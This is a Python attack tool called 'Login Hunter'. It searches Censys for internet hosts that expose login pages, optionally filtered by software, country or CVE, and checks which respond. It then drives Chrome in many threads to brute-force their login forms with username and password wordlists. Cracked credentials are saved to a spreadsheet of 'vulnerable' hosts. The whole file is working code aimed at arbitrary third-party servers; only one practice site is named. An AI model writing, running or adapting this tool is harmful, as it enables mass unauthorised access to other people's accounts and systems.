import censys.search
import requests
import pandas as pd
import threading
import urllib3
from selenium import webdriver
from selenium.webdriver.common.by import By
from selenium.webdriver.common.keys import Keys
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from selenium.common.exceptions import TimeoutException, WebDriverException
import time
from selenium.webdriver.chrome.options import Options

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


def title():
    print(r"""
        _                 _         _   _             _            
        | |               (_)       | | | |           | |           
        | |     ___   __ _ _ _ __   | |_| |_   _ _ __ | |_ ___ _ __ 
        | |    / _ \ / _` | | '_ \  |  _  | | | | '_ \| __/ _ \ '__|
        | |___| (_) | (_| | | | | | | | | | |_| | | | | ||  __/ |   
        \_____/\___/ \__, |_|_| |_| \_| |_/\__,_|_| |_|\__\___|_|   
                    __/ |                                         
                    |___/
    """)


# Initialize Censys Search API client

def initialize_client():
    """
    Initialize the Censys Search API client.

    Returns:
        CensysHosts: The initialized client or None if initialization failed.
    """
    try:
        client = censys.search.CensysHosts()
        return client
    except Exception as e:
        print(f"Failed to initialize client: {e}")
        return None

# Query Censys with parameters
def query(client, hostname, pages, label, vendor=None, num=100, ser_name=None, region=None, vulnerability=None):
    # Construct the search query based on available parameters
    """
    Query Censys with parameters.

    Parameters:
        client (CensysHosts): The Censys Search API client.
        hostname (str): The hostname to search for.
        pages (int): The number of pages of results to retrieve.
        label (str): The label to search for.
        vendor (str, optional): The vendor to search for.
        num (int, optional): The number of results per page. Defaults to 100.
        ser_name (str, optional): The service name to search for.
        region (str, optional): The region to search for.
        vulnerability (str, optional): The vulnerability to search for.

    Returns:
        list: A list of results, which are dictionaries containing IP information.
    """
    
    search = []
    
    if ser_name:
        search.append(f'services.service_name:{ser_name}')
    
    if region:
        search.append(f'location.country_code:{region}')
    
    if hostname:
        search.append(f'services.software.product:{hostname}')

    if vendor:
        search.append(f'services.software.vendor:{vendor}')
    
    if vulnerability:
        search.append(f'vulnerabilities.cve:{vulnerability}')

    if label:
        search.append(f'labels:{label}')
    
    # Join all conditions with AND if multiple conditions are present
    search_query = ' AND '.join(search)
    print(search_query)

    try:
        all_results = []
        for page in range(1, pages + 1):  # Iterate over each page
            #get one page of results
            page_results = client.search(
                search_query,  
                per_page=num,  
                page=page      
            )
            all_results.extend(page_results)  # Add current page's results to the full list

        return all_results
    except Exception as e:
        print(f"Error during Censys query: {e}")
        return []

#saves alive and vulnerable ips to seperate excel files
def save_to_excel(alive, vulnerable):
    """
    Saves the alive and vulnerable IPs to separate Excel files.

    Parameters:
    alive (list): A list of alive IPs.
    vulnerable (list): A list of vulnerable IPs with credentials in the format of a list of dictionaries, each containing 'ip', 'username', and 'password' keys.

    Returns:
    None
    """
    alive_file = "alive_ips.xlsx"
    vulnerable_file = "vulnerable_ips.xlsx"
    
    try:
        # Save alive IPs to Excel
        if alive:
            df_alive = pd.DataFrame({'ip': alive})
            df_alive.to_excel(alive_file, index=False)
            print(f"Alive IPs saved to '{alive_file}'.")
        else:
            print("No alive IPs to save.")

        # Save vulnerable IPs with credentials to Excel
        if vulnerable:
            df_vulnerable = pd.DataFrame(vulnerable)
            df_vulnerable.to_excel(vulnerable_file, index=False)
            print(f"Vulnerable IPs saved to '{vulnerable_file}'.")
        else:
            print("No vulnerable IPs to save.")
    
    except PermissionError as e:
        print(f"Permission denied: {e}")
    except Exception as e:
        print(f"An error occurred while saving to Excel: {e}")

# to check which urls are alive
def check_alive_ips(ips):
    """
    Checks which IPs are alive by sending a GET request to each IP.

    Uses threads to speed up the process of checking multiple IPs.

    Returns a list of alive IPs.

    Parameters:
    ips (list): A list of IPs to check.

    Returns:
    list: A list of alive IPs.
    """
    alive_ips = []  # List to store alive IPs
    lock = threading.Lock()  # Lock to manage access to alive_ips list

    def check_ip(ip):
        """
        Checks if an IP is alive by sending a GET request to it.

        If the request is successful, the IP is considered alive and is added to the alive_ips list.

        Parameters:
        ip (str): The IP to check.

        Returns:
        None
        """
        try:
            response = requests.get(f'http://{ip}', timeout=2)
            if response.status_code == 200:
                print(f"Alive URL: {ip}")
                with lock:  # Lock the section where we append to the list
                    alive_ips.append(ip)  # Append to the alive_ips list
        except requests.RequestException:
            print(f"Dead URL: {ip}")

    threads = []
    for ip in ips:
        thread = threading.Thread(target=check_ip, args=(ip,))
        thread.start()
        threads.append(thread)  # Keep track of threads

    # Wait for all threads to complete
    for thread in threads:
        thread.join()
    
    return alive_ips  

# Function to handle login attempts
def brute_force_login(ip_list, login_paths, username_fields, password_fields, username_file, password_file, success_paths=None, batch_size=8):

    if success_paths is None:
        success_paths = [
            "/dashboard",
            "/home",
            "/profile",
            "/account",
            "/user/home",
            "/admin",
            "/welcome",
            "/secure",
            "/main",
            "/my-account"
        ]

    # Read the username and password files
    with open(username_file, 'r') as f:
        usernames = f.read().splitlines()

    with open(password_file, 'r') as f:
        passwords = f.read().splitlines()

    # List to store successful login data
    successful_logins = []

    # Function to ping the login path
    def ping_login_path(ip, path):
        for s in success_paths:
            if s in ip:
                print(f"Valid login path found: {ip}")
                return ip
                
        url_http = f"http://{ip}/{path}"
        url_https = f"https://{ip}/{path}"
        try:
            # Try HTTPS first
            response = requests.get(url_https, timeout=2)
            if response.status_code == 200:
                print(f"Valid login path found: {url_https}")
                return url_https
        except requests.RequestException as e:
            print(f"Error accessing HTTPS {url_https}: {e}")

        try:
            # Fall back to HTTP
            response = requests.get(url_http, timeout=2)
            if response.status_code == 200:
                print(f"Valid login path found: {url_http}")
                return url_http
        except requests.RequestException as e:
            print(f"Error accessing HTTP {url_http}: {e}")

        return None

    # Function to attempt brute force on a specific login URL
    def attempt_brute_force(ip, login_url, usr, stop_event):
        driver = webdriver.Chrome()
        try:
            driver.get(login_url)
            WebDriverWait(driver, 10).until(EC.presence_of_element_located((By.TAG_NAME, "body")))

            username_field, password_field = None, None
            for u_field in username_fields:
                if username_field != None:
                    break
                for p_field in password_fields:
                    try:
                        username_input = WebDriverWait(driver, 2).until(
                            EC.presence_of_element_located((By.NAME, u_field))
                        )
                        password_input = WebDriverWait(driver, 2).until(
                            EC.presence_of_element_located((By.NAME, p_field))
                        )
                        if username_input and password_input:
                            print(f"Username field found: {u_field}, Password field found: {p_field} on {login_url}")
                            username_field = u_field
                            password_field = p_field
                            break
                    except TimeoutException:
                        continue

            if not username_field or not password_field:
                print(f"Failed to find login fields on {login_url}")
                return

            for pwd in passwords:
                if stop_event.is_set():
                    return
                
                try:
                    driver.get(login_url)
                    username = WebDriverWait(driver, 10).until(EC.presence_of_element_located((By.NAME, username_field)))
                    password = WebDriverWait(driver, 10).until(EC.presence_of_element_located((By.NAME, password_field)))

                    username.send_keys(usr)
                    password.send_keys(pwd)
                    print(usr, pwd)

                    try:
                        login_button = driver.find_element(By.XPATH, "//button[@type='submit']")
                        login_button.click()
                    except:
                        password.send_keys(Keys.ENTER)

                    time.sleep(1)

                    for success in success_paths:
                        if success in driver.current_url:
                            print(f"Successful login for IP: {ip}, username: {usr}, password: {pwd}")
                            successful_logins.append({
                                "ip": ip,
                                "path": login_url,
                                "username_field": username_field,
                                "password_field": password_field,
                                "username": usr,
                                "password": pwd
                            })
                            stop_event.set()
                            return
                except (TimeoutException, WebDriverException) as e:
                    print(f"Failed login attempt with {usr}/{pwd} on {login_url}: {e}")
                    continue
        except Exception as e:
            print(f"Error occurred with IP: {ip}, login URL: {login_url}, error: {e}")
        finally:
            driver.quit()

    def handle_ip(ip):
        stop_event = threading.Event()  # Event to stop threads when a successful login is found
        
        for path in login_paths:
            login_url = ping_login_path(ip, path)
            if login_url:
                break

        ts = []
        for i, usr in enumerate(usernames):
            th = threading.Thread(target=attempt_brute_force, args=(ip, login_url, usr, stop_event))
            try:
                ts.append(th)
                th.start()

                if (i + 1) % batch_size == 0:
                    for th in ts:
                        th.join()
                    ts.clear()

                if stop_event.is_set():
                    break

            except Exception as e:
                print(f"Error with thread: {e}")
                continue

        for th in ts:
            th.join()

    threads = []
    for i, ip in enumerate(ip_list):
        t = threading.Thread(target=handle_ip, args=(ip,))
        threads.append(t)
        t.start()

        if (i + 1) % batch_size == 0:
            for t in threads:
                t.join()
            threads.clear()

    for t in threads:
        t.join()

    return successful_logins

# ask the required details from the user
def take_input():
    # Ask the user for the name of the service
    host_name = input("Enter software product: ")
    if host_name == '':
        host_name = None
    
    vendor = input("Enter software vendor/company (can leave blank): ")
    if vendor == '':
        vendor = None

    service_name = input("Specific service (leave empty if need all): ")
    if service_name == '':
        service_name = None

    # Calculate the number of pages and per-page results needed to meet the user's requirement
    while True:
        try:
            pages = int(input("The number pages you want (per page 100): "))
            if pages > 0:
                break
            else:
                print("Please enter a positive integer.")
        except ValueError:
            print("Please enter a valid input.")

    # Ask the user for the region they want to search in 
    region = input("Enter country code (leave empty for all): ")
    if region == '':
        region = None

    label = input("Add a label, default set to 'login-page' (leave empty if want default or enter 'n' for no label): ")
    if label == '':
        label = 'login-page'
    elif label == 'n':
        label = None

    return host_name, vendor, service_name, pages, region, label

# Basically the main func
def censys_process():
    host_name, vendor, service_name, pages, region, label = take_input()

        # Ask the user for the username and password files, with default values
    usernames_file = input("Enter the filename for usernames (default: short-usernames.txt): ") or "short-usernames.txt"
    passwords_file = input("Enter the filename for passwords (default: short-passwords.txt): ") or "short-passwords.txt"

    client = initialize_client()

    if client:
        # Query for all HTTP servers

        username_fields = [
            'username',
            'adminUser',
            'user-name'
            "user",
            "login",
            "email",
            "user_name",
            "user_login",
            "email_address",
            "uname",
            "user-id",
            "userid",
            "u_name",
            "userId",
            "log",
            "login_id",
            "inputEmail"
        ]

        password_fields = [
            'password',
            'adminPassword',
            'user-password',
            "pass",
            "passwd",
            "pwd",
            "user_pass",
            "passwrd",
            "user_password",
            "login_password",
            "userpass",
            "inputPassword",
            "pwd1",
            "passcode",
            "userpwd",
            "pw",
            "pword"
        ]

        action_paths = [
            "login",
            "user/login",
            "admin/login",
            "signin",
            "user/signin",
            "admin/signin",
            "session/login",
            "account/login",
            "loginProcess",
            "user_login",
            "loginForm",
            "adminLogin",
        ]
        
        results = query(client, host_name,  pages, label, vendor=vendor, ser_name=service_name, region=region)  # Adjust the number of results as needed

        if not results:
            print("No results found from the Censys query.")
            return

        urls = ["practice.expandtesting.com"]
        for page in results:
            for host in page:  
                if 'dns' in host:
                    if 'reverse_dns' in host['dns']:
                        if 'names' in host['dns']['reverse_dns']:
                            for url in host['dns']['reverse_dns']['names']:
                                urls.append(url)

        urls = list(set(urls))

        alive_ips = check_alive_ips(urls)
        
        vulnerable = brute_force_login(alive_ips, action_paths, username_fields, password_fields, usernames_file, passwords_file)

        print("Alive URLs: ", alive_ips)
        print("Vulnerable URLs: ", vulnerable)

        if input("Would you like to save the results to excel files? (y/n): ") == 'y':
            save_to_excel(alive_ips, vulnerable)
        input("Press enter to exit")

if __name__ == '__main__':
    title()
    censys_process()
